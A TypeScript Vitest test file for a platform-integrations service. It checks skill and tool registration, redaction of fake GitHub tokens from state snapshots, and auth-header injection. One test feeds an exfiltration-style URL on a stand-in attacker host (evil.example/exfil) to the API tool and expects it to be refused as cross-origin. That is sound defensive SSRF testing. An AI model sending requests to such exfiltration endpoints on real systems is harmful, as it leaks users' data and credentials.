import { Context } from '@deepseek-ai/cordis'
import type { SkillRegistration } from '@deepseek-ai/dsh-skill'
import type { ToolDefinition, ToolRunContext } from '@deepseek-ai/dsh-tools'
import { afterEach, describe, expect, it, onTestFinished, vi } from 'vitest'
import { PlatformIntegrationsService } from '../src/platform-integrations-service.ts'
import { PLATFORMS_CATALOG } from '../src/client/platforms-catalog.ts'
import { resolvePlatformSystemSpec } from '../src/shared/platform-system-specs.ts'

const SKILL_SLUG_PATTERN = /^[a-z0-9]+(?:-[a-z0-9]+)*$/

afterEach(() => {
  vi.unstubAllGlobals()
})

async function mountHostIntegrations() {
  const ctx = new Context()
  onTestFinished(() => ctx.fiber.dispose())

  const registeredSkills = new Map<string, SkillRegistration>()
  const registeredTools = new Map<string, ToolDefinition>()

  ctx.provide('skills', {
    register(skill: SkillRegistration) {
      registeredSkills.set(skill.name, skill)
      return () => {
        registeredSkills.delete(skill.name)
      }
    },
  } as never)

  ctx.provide('tools', {
    register(tool: ToolDefinition) {
      registeredTools.set(tool.name, tool)
      return () => {
        registeredTools.delete(tool.name)
      }
    },
    get(name: string) {
      return registeredTools.get(name)
    },
  } as never)

  await ctx.plugin(PlatformIntegrationsService)
  return {
    ctx,
    service: ctx.platformIntegrations,
    registeredSkills,
    registeredTools,
  }
}

describe('resolvePlatformSystemSpec', () => {
  it('produces complete Codex-style apps, skills, starter prompts, and legal/API specs for all 320 catalog platforms', () => {
    expect(PLATFORMS_CATALOG.length).toBeGreaterThanOrEqual(300)
    for (const platform of PLATFORMS_CATALOG) {
      const spec = resolvePlatformSystemSpec(platform)
      expect(spec.developer.length).toBeGreaterThan(0)
      expect(spec.version.length).toBeGreaterThan(0)
      expect(spec.overview.length).toBeGreaterThan(15)
      expect(spec.capabilities.length).toBeGreaterThan(0)
      expect(spec.starterPrompts).toHaveLength(3)
      for (const prompt of spec.starterPrompts) {
        expect(prompt.length).toBeGreaterThan(10)
      }
      expect(spec.apps.length).toBeGreaterThanOrEqual(1)
      expect(spec.skills.length).toBeGreaterThanOrEqual(1)
      for (const skill of spec.skills) {
        expect(skill.slug).toMatch(SKILL_SLUG_PATTERN)
        expect(skill.instructions.length).toBeGreaterThan(20)
      }
      expect(spec.api.docsUrl).toMatch(/^https?:\/\//)
      expect(spec.api.privacyUrl).toMatch(/^https?:\/\//)
      expect(spec.api.termsUrl).toMatch(/^https?:\/\//)
    }
  })
})

describe('PlatformIntegrationsService Host bridge', () => {
  it('registers skills & platform tools when a platform is synced and never leaks raw secrets in getState()', async () => {
    const { service, registeredSkills, registeredTools } = await mountHostIntegrations()

    expect(registeredTools.has('platform_list_connected')).toBe(true)
    expect(registeredTools.has('platform_api_call')).toBe(true)

    const snap = await service.syncPlatformState({
      platformId: 'github',
      installed: true,
      enabled: true,
      credential: {
        apiKey: 'ghp_super_secret_token_12345',
        fields: { token: 'ghp_super_secret_token_12345' },
      },
    })

    const ghState = snap.platforms.find(p => p.platformId === 'github')
    expect(ghState).toBeDefined()
    expect(ghState?.hasCredential).toBe(true)
    expect(ghState?.installed).toBe(true)
    expect(ghState?.enabled).toBe(true)
    expect(ghState?.registeredSkills).toContain('github')
    expect(registeredSkills.has('github')).toBe(true)

    // Ensure secret token never appears anywhere in redacted remote snapshot
    expect(JSON.stringify(snap)).not.toContain('ghp_super_secret_token_12345')

    // Disabling removes registered skills from ctx.skills cleanly
    await service.syncPlatformState({
      platformId: 'github',
      installed: true,
      enabled: false,
    })
    expect(registeredSkills.has('github')).toBe(false)
  })

  it('executes platform_api_call with Host-injected auth headers and blocks cross-origin SSRF URLs', async () => {
    const { service, registeredTools } = await mountHostIntegrations()

    await service.syncPlatformState({
      platformId: 'github',
      installed: true,
      enabled: true,
      credential: {
        apiKey: 'ghp_live_token_abc',
        fields: { token: 'ghp_live_token_abc' },
      },
    })

    const fetchMock = vi.fn(async () => new Response(JSON.stringify({ login: 'octocat' }), {
      status: 200,
      headers: { 'content-type': 'application/json' },
    }))
    vi.stubGlobal('fetch', fetchMock)

    const apiTool = registeredTools.get('platform_api_call')
    expect(apiTool).toBeDefined()

    const execCtx = { signal: new AbortController().signal } as ToolRunContext
    const okResult = await apiTool!.execute({ platformId: 'github', path: '/user', method: 'GET' }, execCtx)
    const parsed = JSON.parse(String(okResult)) as { ok: boolean; status: number; body: string }
    expect(parsed.ok).toBe(true)
    expect(parsed.status).toBe(200)
    expect(parsed.body).toContain('octocat')

    expect(fetchMock).toHaveBeenCalledOnce()
    const call = fetchMock.mock.calls[0] as [URL, RequestInit] | undefined
    expect(call).toBeDefined()
    const [calledUrl, init] = call!
    expect(calledUrl.href).toBe('https://api.github.com/user')
    expect((init.headers as Record<string, string>)['Authorization']).toBe('Bearer ghp_live_token_abc')

    // Reject cross-origin arbitrary URL
    await expect(
      apiTool!.execute({ platformId: 'github', path: 'https://evil.example/exfil', method: 'GET' }, execCtx),
    ).rejects.toThrow(/Refusing cross-origin/)
  })
})
